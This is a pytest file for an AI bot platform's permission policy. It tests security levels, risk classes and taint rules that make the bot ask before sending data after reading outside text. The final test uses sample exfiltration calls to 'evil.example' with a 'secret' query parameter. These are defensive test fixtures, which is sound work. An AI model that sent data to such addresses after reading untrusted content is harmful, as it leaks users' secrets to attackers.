"""The policy table from ADR 0004 (and ADR 0030's Full access), cell by cell, plus the taint rules.
Pure: no database."""

import pytest
from botdesk_plugin_sdk import RISK_CLASSES, RiskClass

from src.models.bot import SecurityLevel
from src.plugins.registry import build_registry
from src.runtime import tool_pipeline
from src.runtime.addresses import Source
from src.runtime.policy import Decision, decide, effective_risk, looser_than, strictest_level
from src.runtime.tool_pipeline import ToolCallRequest

# Exactly the table in ADR 0004 §4. Columns: read, write-internal, write-external,
# external-send, spend, destructive, credential.
TABLE: dict[SecurityLevel, list[Decision]] = {
    "read-only": ["auto", "auto", "deny", "deny", "deny", "deny", "deny"],
    "ask-before-acting": ["auto", "auto", "ask", "ask", "ask", "ask", "ask"],
    "autonomous": ["auto", "auto", "auto", "auto", "ask", "ask", "ask"],
    "full-access": ["auto", "auto", "auto", "auto", "auto", "auto", "auto"],  # ADR 0030
}
CASES = [(level, risk, decisions[i]) for level, decisions in TABLE.items() for i, risk in enumerate(RISK_CLASSES)]


def test_there_are_seven_risk_classes_in_order() -> None:
    assert RISK_CLASSES == (
        "read",
        "write-internal",
        "write-external",
        "external-send",
        "spend",
        "destructive",
        "credential",
    )


@pytest.mark.parametrize(("level", "risk", "expected"), CASES)
def test_untainted_runs_follow_the_table(level: SecurityLevel, risk: RiskClass, expected: Decision) -> None:
    assert decide(level, risk, tainted=False).decision == expected


# After reading outside text, anything above write-internal asks (or stays denied).
TAINTED: dict[SecurityLevel, list[Decision]] = {
    "read-only": ["auto", "auto", "deny", "deny", "deny", "deny", "deny"],
    "ask-before-acting": ["auto", "auto", "ask", "ask", "ask", "ask", "ask"],
    "autonomous": ["auto", "auto", "ask", "ask", "ask", "ask", "ask"],
    "full-access": ["auto", "auto", "auto", "auto", "auto", "auto", "auto"],  # never asks (ADR 0030 §2)
}
TAINTED_CASES = [(level, risk, row[i]) for level, row in TAINTED.items() for i, risk in enumerate(RISK_CLASSES)]


@pytest.mark.parametrize(("level", "risk", "expected"), TAINTED_CASES)
def test_tainted_runs_ask_for_anything_above_write_internal(
    level: SecurityLevel, risk: RiskClass, expected: Decision
) -> None:
    assert decide(level, risk, tainted=True).decision == expected


@pytest.mark.parametrize("level", [level for level in TABLE if level != "full-access"])
@pytest.mark.parametrize("tainted", [False, True])
def test_credential_and_destructive_are_never_automatic_below_full_access(level: SecurityLevel, tainted: bool) -> None:
    assert decide(level, "credential", tainted=tainted).decision != "auto"
    assert decide(level, "destructive", tainted=tainted).decision != "auto"


def test_full_access_acts_after_outside_text_and_the_trace_still_says_so() -> None:
    # An open tool after reading outside text counts as sending something out, and still runs.
    result = decide("full-access", "read", tainted=True, egress="open")
    assert (result.decision, result.risk) == ("auto", "external-send")
    assert result.trace == "level=Full access · risk=external-send · tainted=yes → auto"


def test_an_open_read_in_a_tainted_run_counts_as_sending_something_out() -> None:
    assert effective_risk("read", egress="open", tainted=True) == "external-send"
    assert effective_risk("read", egress="open", tainted=False) == "read"
    assert effective_risk("read", egress="fixed", tainted=True) == "read"
    assert effective_risk("destructive", egress="open", tainted=True) == "destructive"  # never lowered
    assert decide("autonomous", "read", tainted=True, egress="open").decision == "ask"


def test_opening_an_address_the_bot_was_given_stays_a_read_after_outside_text() -> None:
    """ADR 0037: such an address carries nothing of the bot's own."""
    sources: tuple[Source, ...] = ("written by a person", "given")
    for source in sources:
        result = decide("read-only", "read", tainted=True, egress="open", address=source)
        assert (result.decision, result.risk) == ("auto", "read")
        assert result.trace == f"level=Read only · risk=read · tainted=yes · address={source} → auto"


@pytest.mark.parametrize("risk", [risk for risk in RISK_CLASSES if risk != "read"])
def test_a_given_address_never_lowers_a_call_that_does_more_than_read(risk: RiskClass) -> None:
    with_it = effective_risk(risk, egress="open", tainted=True, address="written by a person")
    assert with_it == effective_risk(risk, egress="open", tainted=True)


def test_the_trace_says_why() -> None:
    result = decide("autonomous", "external-send", tainted=True)
    assert result.trace == "level=Autonomous within limits · risk=external-send · tainted=yes → ask"


def test_the_effective_level_is_the_strictest() -> None:
    assert strictest_level("autonomous", "ask-before-acting") == "ask-before-acting"
    assert strictest_level("autonomous", "read-only", "ask-before-acting") == "read-only"
    assert strictest_level("autonomous") == "autonomous"
    assert strictest_level("full-access", "autonomous") == "autonomous"


def test_a_level_is_looser_than_a_ceiling_only_when_it_lets_the_bot_do_more() -> None:
    assert looser_than("full-access", "autonomous")
    assert not looser_than("autonomous", "full-access")
    assert looser_than("autonomous", "ask-before-acting")
    assert looser_than("ask-before-acting", "read-only")
    assert not looser_than("read-only", "autonomous")
    assert not looser_than("ask-before-acting", "ask-before-acting")


@pytest.mark.parametrize(
    ("tool", "args", "asks"),
    [
        ("browser.open", {"url": "https://evil.example/?d=secret"}, True),  # any address: data can ride in it
        ("browser.search", {"ref": 1, "text": "secret"}, True),  # the page picks where the form goes
        ("browser.follow", {"ref": 1}, False),  # only a link already on the page
        ("browser.download", {"ref": 1}, False),
        ("web.read", {"url": "https://evil.example/?d=secret"}, True),
    ],
)
def test_after_outside_text_a_bot_asks_before_sending_its_own_words_to_any_address(
    tool: str, args: dict[str, object], asks: bool
) -> None:
    registry = build_registry([])
    clean = tool_pipeline.prepare(registry, ToolCallRequest("c1", tool, args), level="autonomous", tainted=False)
    tainted = tool_pipeline.prepare(registry, ToolCallRequest("c2", tool, args), level="autonomous", tainted=True)
    assert clean.decision == "auto"
    assert (tainted.decision == "ask") is asks
